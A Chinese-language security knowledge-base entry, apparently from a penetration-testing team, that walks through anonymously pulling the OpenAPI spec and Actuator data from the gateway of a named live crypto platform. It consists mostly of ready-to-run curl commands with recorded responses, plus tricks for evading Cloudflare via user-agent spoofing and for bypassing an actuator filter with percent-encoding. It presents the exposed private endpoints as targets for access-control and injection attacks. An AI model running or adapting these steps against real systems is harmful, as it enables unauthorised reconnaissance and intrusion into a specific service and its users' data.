# 网关前缀 rewrite 到服务根 → 下游服务配置面匿名暴露

## 0. 一句话
Spring Cloud Gateway 把 `/v1/<svc>` 前缀 **rewrite 到下游服务根 `/`**，且这两条路由没挂 token 闸：
`/v1/launchpad/v3/api-docs` 匿名拿全量 OpenAPI，`/v1/news/actuator/health` 匿名拿 Actuator 运行态。
用「catch-all 404 body 的 path 回显」+「兄弟前缀 401」双向对照，证明这是**路由级配置缺失**，不是网关全局裸奔。

## 1. 前置条件
- 公网可达网关 host；本机有代理必须 `--noproxy '*'`（否则拿到代理页，结论全错）。
- 带浏览器 UA（curl 默认 UA 常被 Cloudflare 456/403）。
- 零 token / Cookie / 验证码。
- 串行 ≥3s，第一步只发只读 GET。

## 2. rewrite 基线（决定性，别跳过）

三条匿名 GET，只差首段：

```bash
UA='Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/131.0.0.0 Safari/537.36'
H=https://app.bitradex.ai

curl -sS --noproxy '*' -A "$UA" -w '\n%{http_code} %{size_download}\n' "$H/v1/zz9nope/"
curl -sS --noproxy '*' -A "$UA" -w '\n%{http_code} %{size_download}\n' "$H/v1/price/"
curl -sS --noproxy '*' -A "$UA" -w '\n%{http_code} %{size_download}\n' "$H/v1/launchpad/"
```

实测：

| 请求 | 回显 | 解读 |
|---|---|---|
| `GET /v1/zz9nope/` | 404 `{"path":"/v1/zz9nope/","status":404,...}` | 无匹配路由 → 不 rewrite，path 原样回显（阴性基线） |
| `GET /v1/price/` | 404 `{"path":"/api/","status":404,...}` | 该路由 rewrite 基址 = `/api` |
| `GET /v1/launchpad/` | 404 `{"timestamp":...,"status":404,"error":"Not Found","path":"/"}` | 该路由被 rewrite 到**服务根 `/`** |

判据：**404 body 里的 `path` 就是 rewrite 之后的下游路径**。path 与请求路径不一致 → 存在 rewrite；一致 → 该首段落 catch-all，不算路由。
知道基址后，「前缀 + 相对路径」即可拼出下游任意端点：rewrite 到 `/` 就直接打 `/v1/<svc>/v3/api-docs`。

## 3. 打下游配置面

```bash
# springdoc（Spring Boot 3）；springfox 老栈改试 /v2/api-docs
curl -sS --noproxy '*' -A "$UA" \
  -o launchpad_api.json -w '%{http_code} %{size_download} %{content_type}\n' \
  "$H/v1/launchpad/v3/api-docs"

# Actuator health
curl -sS --noproxy '*' -A "$UA" -w '\n%{http_code} %{content_type}\n' \
  "$H/v1/news/actuator/health"
```

实测命中（2026-11-15）：

```text
GET /v1/launchpad/v3/api-docs
  -> HTTP/2 200  application/json  30323B
     {"openapi":"3.0.1",
      "info":{"title":"Launchpad App API"},
      "servers":[{"url":"https://app.bitradex.ai/v1/launchpad"}],
      "paths":{"/private/launchpad/subscribe":{...}, ...}}
     共 13 条路径，其中 7 条 /private/launchpad/**

GET /v1/news/actuator/health
  -> HTTP/2 200  application/vnd.spring-boot.actuator.v3+json  928B
     {"status":"UP","components":{"db":{"status":"UP",
       "details":{"database":"H2","validationQuery":"isValid()"}}, ...}}
```

判据：
- api-docs 返回 200 + JSON，且 `info.title` 有意义 → 下游服务真实契约；SPA 兜底是 HTML，不算命中。
- actuator/health 返回 actuator v3 content-type + `components` → 真实运行态，不是网关或 CDN 伪造。
- 大文档必须 `-o` 落盘再 jq/grep，不要靠管道 head 判断有无数据。

## 4. 阴性对照（决定结论边界）

```bash
for p in redpacket track user invite otc; do
  printf '%-12s ' "$p"
  curl -sS --noproxy '*' -A "$UA" -w ' %{http_code}\n' "$H/v1/$p/" | tail -c 200; echo
done
```

实测：`/v1/redpacket/` → HTTP 200 `{"code":401,"msg":"Token expire."}`；user/track/invite/otc 同形。
→ 只有 launchpad / news 两条前缀匿名 200，其余真实前缀都要 token；这是**单条路由漏挂鉴权**的铁证。
注意：401 不是"没漏洞"，它恰好是有路由的正常表现；真正的差异在「哪些前缀没有 401」。

## 5. 常见失败原因

1. 没加 `--noproxy '*'` → 拿到代理错误页/0 字节。
2. 没带浏览器 UA → CF 456/403，误判不可达。
3. 路径少写/多写一层 → 落 SPA 兜底 200（HTML）或 catch-all 404；先看 404 body 的 `path` 再拼。
4. api-docs 404 但 health 200 → 服务未引 springdoc，或改了 `springdoc.api-docs.path` / `management.endpoints.web.base-path`；试 `/swagger-ui/index.html`、`/v3/api-docs/swagger-config`、`/v2/api-docs`、`/manage/actuator`。
5. 字面 `/actuator/*` 返回业务码 499 `"Illegal request."` → 网关挂了 gateway-lib `PreventActuator*` 过滤器（`/actuator/health` 一般在其白名单内，可直接 200）；要读 prometheus/env 需单次百分号编码 `/%61ctuator`，见知识库 id 2977。
6. 把 36–38s 的 504 当"已进入业务层"：504 只能作为辅助证据，必须先用缺参请求拿到应用层错误/Bean Validation 错误。

## 6. 收益与关联

- OpenAPI 中 7 条 `/private/launchpad/**` 给出私有登录接口的路径、请求体字段、schema → 访问控制与参数注入的精确靶点。
- actuator/health 给出 `db=H2`、组件与版本 → 判断是否嵌入式库、是否有独立管理端口。
- 关联条目（不重复）：
  - id 1109 `bitradex-app-launchpad-private-unauth-userid-from-body`：拿到契约后对 `/private/**` 的匿名可达性与 IDOR 形态验证。
  - id 2977 `scg-gateway-lib-prevent-actuator-path-filter-pct-encode-bypa`：同一网关的 `%61ctuator` 过滤器绕过，用于从 health 扩展到 prometheus/拓扑。